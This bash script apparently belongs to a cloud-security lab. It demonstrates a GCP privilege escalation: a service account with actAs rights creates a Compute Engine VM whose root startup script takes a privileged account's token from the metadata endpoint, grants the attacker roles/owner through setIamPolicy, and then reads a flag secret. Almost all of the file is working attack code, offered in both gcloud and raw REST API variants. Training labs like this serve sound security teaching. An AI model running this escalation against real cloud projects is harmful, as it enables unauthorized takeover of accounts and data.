#!/bin/bash

# Demo script for gcp-compute-001-iam-serviceaccountsactas+compute-instancescreate
#
# Attack: starting_sa holds iam.serviceAccounts.actAs on target_sa (SA-scoped)
# plus the Compute Engine VM-creation permissions on the project (via minimal
# custom roles). It creates a new Compute Engine VM with target_sa attached and
# a startup script that runs as root on boot. The startup script:
#   a. reads target_sa's OAuth2 access token from the GCE metadata endpoint
#      (reachable only from INSIDE the VM, never exposed to the attacker), then
#   b. uses that token AS target_sa to call cloudresourcemanager projects.setIamPolicy,
#      adding starting_sa to roles/owner (reading the current policy first so
#      existing bindings are preserved).
#
# This is an ON-VM IAM mutation — the token never leaves the VM, so NO attacker-
# controlled callback endpoint is required. The attack is fully self-contained.
#
# Win condition: after the VM boots and the startup script runs, starting_sa has
# roles/owner and reads the CTF flag using its own (newly elevated) credentials —
# no raw stolen token needed.
#
# Modes:
#   Default (gcloud): uses gcloud compute instances create
#   --api-only:       uses the raw compute.instances.insert v1 REST API via curl
#                     (actAs is enforced ASYNCHRONOUSLY — we poll the zone operation)
#
# Credential model (no static SA keys):
#   Terraform granted YOUR ADC identity serviceAccountTokenCreator on starting_sa.
#   Both modes impersonate starting_sa via --impersonate-service-account.

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
DIM='\033[2m'

ATTACK_COMMANDS=()
USE_GCLOUD=true

for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
        *) echo -e "${RED}Unknown flag: $arg${NC}"; echo "Usage: $0 [--api-only]"; exit 1 ;;
    esac
done

show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}GCP-COMPUTE-001: Compute Engine VM actAs IAM Mutation Demo${NC}"
if $USE_GCLOUD; then
    echo -e "${GREEN}Mode: gcloud (default)${NC}"
    echo "  Uses gcloud compute instances create — clearest command sequence."
    echo "  Run with --api-only for the minimal raw compute.instances.insert version."
else
    echo -e "${GREEN}Mode: raw API (--api-only)${NC}"
    echo "  Uses the raw compute.instances.insert REST API — minimal permission surface."
fi
echo -e "${GREEN}========================================${NC}\n"

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

# Step 1: Retrieve scenario configuration from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd "$SCRIPT_DIR/../../../../../../../gcp"

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | \
    jq -r '.gcp_single_account_privesc_one_hop_to_admin_gcp_compute_001_iam_serviceaccountsactas_compute_instancescreate.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output for gcp-compute-001${NC}"
    echo "Make sure you have deployed this scenario: plabs apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT"   | jq -r '.target_sa_email')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT"    | jq -r '.flag_secret_id')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.deployer_email')
REGION=$(echo "$MODULE_OUTPUT"            | jq -r '.region')
# Zone is region-derived unless the module exposes an explicit zone output.
ZONE=$(echo "$MODULE_OUTPUT"              | jq -r '.zone // empty')
[ -z "$ZONE" ] || [ "$ZONE" = "null" ] && ZONE="${REGION}-a"
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)
[ -z "$PROJECT_ID" ] && PROJECT_ID=$(echo "$MODULE_OUTPUT" | jq -r '.project_id // empty')
RESOURCE_SUFFIX=$(terraform output -raw resource_suffix 2>/dev/null)

cd - > /dev/null

for var_name in STARTING_SA_EMAIL TARGET_SA_EMAIL FLAG_SECRET_ID PROJECT_ID REGION ZONE; do
    val="${!var_name}"
    if [ -z "$val" ] || [ "$val" = "null" ]; then
        echo -e "${RED}Error: Could not extract $var_name from Terraform output${NC}"
        exit 1
    fi
done

echo "Starting SA (no project role): $STARTING_SA_EMAIL"
echo "Target SA   (roles/owner):     $TARGET_SA_EMAIL"
echo "Deployer    (your ADC):        $DEPLOYER_EMAIL"
echo "Region / Zone:                 $REGION / $ZONE"
echo "Project:                       $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Hard-fail if the active gcloud CLI account differs from the deployer who holds
# the impersonation grant — otherwise every --impersonate-service-account call fails.
CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ -n "$DEPLOYER_EMAIL" ] && [ "$DEPLOYER_EMAIL" != "null" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from the${NC}"
    echo -e "${RED}deployer account that provisioned the impersonation grant ($DEPLOYER_EMAIL).${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    exit 1
fi

# Deterministic, identifiable VM name so cleanup_attack.sh can find it.
VM_NAME="pl-cmp001-attack-vm-${RESOURCE_SUFFIX:-demo}"

# Temp file for the startup script — cleaned up in exit trap.
STARTUP_FILE=$(mktemp)

cleanup_on_exit() {
    local EXIT_CODE=$?
    trap - EXIT INT TERM
    rm -f "$STARTUP_FILE"
    exit $EXIT_CODE
}
trap cleanup_on_exit EXIT INT TERM

echo -e "${YELLOW}Waiting for IAM bindings to propagate (15s)...${NC}"
sleep 15
echo -e "${GREEN}✓ Propagation wait complete${NC}\n"

# Step 2: Confirm we can act as starting_sa (token mint check) and that it
# cannot yet read the flag.
echo -e "${YELLOW}Step 2: Confirming starting SA identity and lack of project privilege${NC}"

STARTING_SA_TOKEN=""
for attempt in $(seq 1 8); do
    STARTING_SA_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$STARTING_SA_TOKEN" ] && break
    if [ "$attempt" -eq 8 ]; then
        echo -e "${RED}✗ Could not mint token for starting SA after ~90s${NC}"
        exit 1
    fi
    echo -e "${DIM}  Token mint denied (IAM grant still propagating) — retrying in 12s...${NC}"
    sleep 12
done

TOKEN_EMAIL=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${STARTING_SA_TOKEN}" \
    | jq -r '.email // empty')
unset STARTING_SA_TOKEN
if [ "$TOKEN_EMAIL" != "$STARTING_SA_EMAIL" ]; then
    echo -e "${RED}✗ Token does not belong to starting SA (got: ${TOKEN_EMAIL:-none})${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Acting as $STARTING_SA_EMAIL (identity confirmed)${NC}"

# Confirm starting_sa cannot read the flag (pre-attack baseline).
if gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
    echo -e "${YELLOW}Note: starting SA can already read the secret — the IAM mutation may have occurred already${NC}"
else
    echo -e "${GREEN}✓ Confirmed: starting SA cannot read the flag (no project role, as expected)${NC}"
fi
echo ""

# Step 3: Build the startup script that runs as root on the VM.
#
# The script reads target_sa's OAuth2 token from the GCE metadata endpoint
# (only reachable from inside the VM), reads the current project IAM policy as
# target_sa, appends starting_sa to roles/owner (preserving all existing
# bindings via python3 — present on the debian-12 image), and writes it back
# via setIamPolicy. The token never leaves the VM.
echo -e "${YELLOW}Step 3: Building the on-VM startup script (reads target_sa token from metadata, calls setIamPolicy)${NC}"

cat > "$STARTUP_FILE" <<STARTUP_EOF
#!/bin/bash
# Runs as root at VM boot. Uses the attached target_sa identity from metadata.
set -e
exec > /var/log/pl-cmp001-setiam.log 2>&1

METADATA_URL="http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
PROJECT_ID="${PROJECT_ID}"
NEW_MEMBER="serviceAccount:${STARTING_SA_EMAIL}"

# a. Read the attached SA's (target_sa) OAuth2 access token from the metadata endpoint.
TOKEN=\$(curl -s -H "Metadata-Flavor: Google" "\$METADATA_URL" \
    | python3 -c "import sys, json; print(json.load(sys.stdin)['access_token'])")

# b. Read the current project IAM policy as target_sa (preserve existing bindings).
CURRENT_POLICY=\$(curl -s -X POST \
    -H "Authorization: Bearer \$TOKEN" \
    -H "Content-Type: application/json" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/\${PROJECT_ID}:getIamPolicy")

# c. Add starting_sa to roles/owner (or create the binding), then setIamPolicy.
NEW_BODY=\$(echo "\$CURRENT_POLICY" | NEW_MEMBER="\$NEW_MEMBER" python3 -c "
import sys, json, os
member = os.environ['NEW_MEMBER']
policy = json.load(sys.stdin)
bindings = policy.setdefault('bindings', [])
for b in bindings:
    if b.get('role') == 'roles/owner':
        members = b.setdefault('members', [])
        if member not in members:
            members.append(member)
        break
else:
    bindings.append({'role': 'roles/owner', 'members': [member]})
print(json.dumps({'policy': policy}))
")

curl -s -X POST \
    -H "Authorization: Bearer \$TOKEN" \
    -H "Content-Type: application/json" \
    -d "\$NEW_BODY" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/\${PROJECT_ID}:setIamPolicy"

echo "pl-cmp001: setIamPolicy call complete"
STARTUP_EOF

echo -e "${GREEN}✓ Built startup script (adds $STARTING_SA_EMAIL to roles/owner as target_sa)${NC}\n"

# Step 4: [EXPLOIT] Create the attacker VM with target_sa attached + the startup script.
echo -e "${YELLOW}Step 4: [EXPLOIT] Creating VM with target_sa attached as $STARTING_SA_EMAIL${NC}"

VM_CREATED=false
if $USE_GCLOUD; then
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud compute instances create $VM_NAME --zone=$ZONE --machine-type=e2-micro --image-family=debian-12 --image-project=debian-cloud --service-account=$TARGET_SA_EMAIL --scopes=cloud-platform --metadata-from-file=startup-script=<startup> --impersonate-service-account=$STARTING_SA_EMAIL"

    if gcloud compute instances create "$VM_NAME" \
            --zone="$ZONE" \
            --machine-type=e2-micro \
            --image-family=debian-12 \
            --image-project=debian-cloud \
            --service-account="$TARGET_SA_EMAIL" \
            --scopes=cloud-platform \
            --metadata-from-file=startup-script="$STARTUP_FILE" \
            --impersonate-service-account="$STARTING_SA_EMAIL" \
            --project="$PROJECT_ID" 2>/dev/null; then
        VM_CREATED=true
        echo -e "${GREEN}✓ Created VM: $VM_NAME (target_sa attached, startup script installed)${NC}"
    else
        echo -e "${RED}✗ Failed to create VM${NC}"
        echo "Check that starting_sa holds compute.instances.create and iam.serviceAccounts.actAs on target_sa."
        exit 1
    fi
else
    # Raw compute.instances.insert v1 API. actAs is enforced ASYNCHRONOUSLY —
    # the insert returns a RUNNING operation, and the operation fails later if
    # actAs is missing. We therefore poll the zone operation to DONE and inspect
    # it for an error.
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    if [ -z "$ACCESS_TOKEN" ]; then
        echo -e "${RED}✗ Could not mint access token for $STARTING_SA_EMAIL${NC}"
        exit 1
    fi

    # The startup script goes into metadata.items as a plain string value.
    STARTUP_CONTENT=$(cat "$STARTUP_FILE")

    INSERT_BODY=$(jq -n \
        --arg name "$VM_NAME" \
        --arg zone "$ZONE" \
        --arg project "$PROJECT_ID" \
        --arg sa "$TARGET_SA_EMAIL" \
        --arg startup "$STARTUP_CONTENT" \
        '{
          name: $name,
          machineType: ("zones/" + $zone + "/machineTypes/e2-micro"),
          disks: [{
            boot: true,
            autoDelete: true,
            initializeParams: {
              sourceImage: "projects/debian-cloud/global/images/family/debian-12"
            }
          }],
          networkInterfaces: [{
            network: ("projects/" + $project + "/global/networks/default"),
            accessConfigs: [{ type: "ONE_TO_ONE_NAT", name: "External NAT" }]
          }],
          serviceAccounts: [{
            email: $sa,
            scopes: ["https://www.googleapis.com/auth/cloud-platform"]
          }],
          metadata: {
            items: [{ key: "startup-script", value: $startup }]
          }
        }')

    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST 'https://compute.googleapis.com/compute/v1/projects/$PROJECT_ID/zones/$ZONE/instances' -d '{...serviceAccounts=$TARGET_SA_EMAIL + metadata.startup-script...}' (compute.instances.insert + actAs enforced async)"

    INSERT_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d "$INSERT_BODY" \
        "https://compute.googleapis.com/compute/v1/projects/${PROJECT_ID}/zones/${ZONE}/instances")

    INSERT_ERROR=$(echo "$INSERT_RESPONSE" | jq -r '.error.message // empty')
    if [ -n "$INSERT_ERROR" ]; then
        echo -e "${RED}✗ instances.insert failed: $INSERT_ERROR${NC}"
        echo "Response: $INSERT_RESPONSE"
        exit 1
    fi

    OP_NAME=$(echo "$INSERT_RESPONSE" | jq -r '.name // empty')
    if [ -z "$OP_NAME" ]; then
        echo -e "${RED}✗ instances.insert returned no operation name${NC}"
        echo "Response: $INSERT_RESPONSE"
        exit 1
    fi
    echo -e "${DIM}  insert accepted — polling zone operation $OP_NAME (actAs enforced here)...${NC}"

    OP_DONE=false
    for i in $(seq 1 24); do
        sleep 5
        OP_RESPONSE=$(curl -s \
            -H "Authorization: Bearer $ACCESS_TOKEN" \
            "https://compute.googleapis.com/compute/v1/projects/${PROJECT_ID}/zones/${ZONE}/operations/${OP_NAME}")
        OP_STATUS=$(echo "$OP_RESPONSE" | jq -r '.status // empty')
        if [ "$OP_STATUS" = "DONE" ]; then
            OP_ERR=$(echo "$OP_RESPONSE" | jq -r '.error.errors[0].message // empty')
            if [ -n "$OP_ERR" ]; then
                echo -e "${RED}✗ VM create operation failed: $OP_ERR${NC}"
                echo "If this is a PERMISSION_DENIED on actAs, starting_sa lacks iam.serviceAccounts.actAs on target_sa."
                exit 1
            fi
            OP_DONE=true
            break
        fi
        echo "  VM still provisioning... ($((i * 5))s elapsed)"
    done
    if ! $OP_DONE; then
        echo -e "${RED}✗ Timed out waiting for VM create operation${NC}"
        exit 1
    fi
    VM_CREATED=true
    echo -e "${GREEN}✓ Created VM via raw API: $VM_NAME (target_sa attached)${NC}"
fi
echo ""

# Step 5: Wait for the VM to boot and the startup script to perform the IAM mutation.
echo -e "${YELLOW}Step 5: Waiting for VM boot + startup script to grant roles/owner (~60-120s)${NC}"
echo -e "${DIM}  The startup script reads target_sa's token from metadata and calls setIamPolicy.${NC}"

OWNER_CONFIRMED=false
for i in $(seq 1 18); do
    sleep 10
    # Observation: read the project IAM policy with the deployer ADC.
    POLICY_CHECK=$(gcloud projects get-iam-policy "$PROJECT_ID" --format=json 2>/dev/null | \
        jq -r --arg sa "serviceAccount:${STARTING_SA_EMAIL}" \
            '.bindings[] | select(.role == "roles/owner") | .members[] | select(. == $sa)' 2>/dev/null)
    if [ -n "$POLICY_CHECK" ]; then
        OWNER_CONFIRMED=true
        break
    fi
    echo "  Waiting for on-VM IAM mutation to land... ($((i * 10))s elapsed)"
done

if ! $OWNER_CONFIRMED; then
    echo -e "${YELLOW}Note: IAM binding not visible after ~180s — will try reading the flag anyway${NC}"
    echo "The VM may need more boot time. Inspect the startup log on the VM if needed:"
    echo "  gcloud compute ssh $VM_NAME --zone=$ZONE --command='sudo cat /var/log/pl-cmp001-setiam.log'"
    sleep 30
else
    echo -e "${GREEN}✓ starting_sa ($STARTING_SA_EMAIL) now has roles/owner on project $PROJECT_ID${NC}"
fi
echo ""

# Step 6: [THE ATTACK] Read the CTF flag as starting_sa with its own newly-elevated creds.
echo -e "${YELLOW}Step 6: [EXPLOIT] Reading the CTF flag as starting_sa (now roles/owner)${NC}"
show_attack_cmd "$STARTING_SA_EMAIL (roles/owner — just granted by the on-VM startup script)" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"

FLAG_VALUE=""
for RETRY in 1 2 3 4 5; do
    FLAG_VALUE=$(gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$FLAG_VALUE" ] && break
    echo "  Retrying flag read (IAM may still be propagating)... retry $RETRY"
    sleep 15
done

if [ -z "$FLAG_VALUE" ]; then
    echo -e "${RED}✗ Could not read flag as starting_sa after several attempts${NC}"
    echo "The on-VM IAM mutation may not have fired yet. Inspect the VM startup log:"
    echo "  gcloud compute ssh $VM_NAME --zone=$ZONE --command='sudo cat /var/log/pl-cmp001-setiam.log'"
    echo "Then retry:"
    echo "  gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"
    exit 1
fi

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. ADC identity ($DEPLOYER_EMAIL) acted as $STARTING_SA_EMAIL, which used its"
echo "   compute.instances.create + actAs grant on $TARGET_SA_EMAIL to create a VM"
echo "   with target_sa attached and a root startup script"
echo "2. On boot the startup script read target_sa's token from the GCE metadata"
echo "   endpoint and called projects.setIamPolicy AS target_sa (token never left the VM)"
echo "3. The setIamPolicy call added $STARTING_SA_EMAIL to roles/owner"
echo "4. starting_sa read the CTF flag using its own (newly elevated) credentials"
echo ""
echo -e "${YELLOW}Why self-contained:${NC}"
echo "   The attacker never receives target_sa's token — the IAM mutation happens"
echo "   on the VM. No attacker-controlled callback endpoint is required."

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_SA_EMAIL"
echo "    -> (compute.instances.create + iam.serviceAccounts.actAs on target_sa — THE VULNERABILITY)"
echo "    -> creates VM $VM_NAME with target_sa attached + root startup script"
echo "    -> startup script reads target_sa token from GCE metadata endpoint"
echo "    -> setIamPolicy (as target_sa) adds $STARTING_SA_EMAIL to roles/owner"
echo "    -> (roles/owner on project $PROJECT_ID)"
echo "    -> CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

if $USE_GCLOUD; then
    echo -e "\n${YELLOW}Note on gcloud vs. raw API permissions:${NC}"
    echo "  This demo used 'gcloud compute instances create', the natural attacker tool."
    echo "  The 2 gcloud-mechanic permissions (in starting_sa's helpful role but NOT"
    echo "  needed by the raw compute.instances.insert API) are:"
    echo ""
    echo "    compute.instances.get         — gcloud GETs the instance after create to display it"
    echo "    resourcemanager.projects.get  — gcloud calls GET /v1/projects/{id} unconditionally"
    echo ""
    echo "  To see the attack with only the true minimum permissions, run:"
    echo -e "  ${CYAN}\$ ./demo_attack.sh --api-only${NC}"
fi

echo -e "\n${YELLOW}To clean up:${NC} ./cleanup_attack.sh"
echo ""

touch "$SCRIPT_DIR/.demo_active"
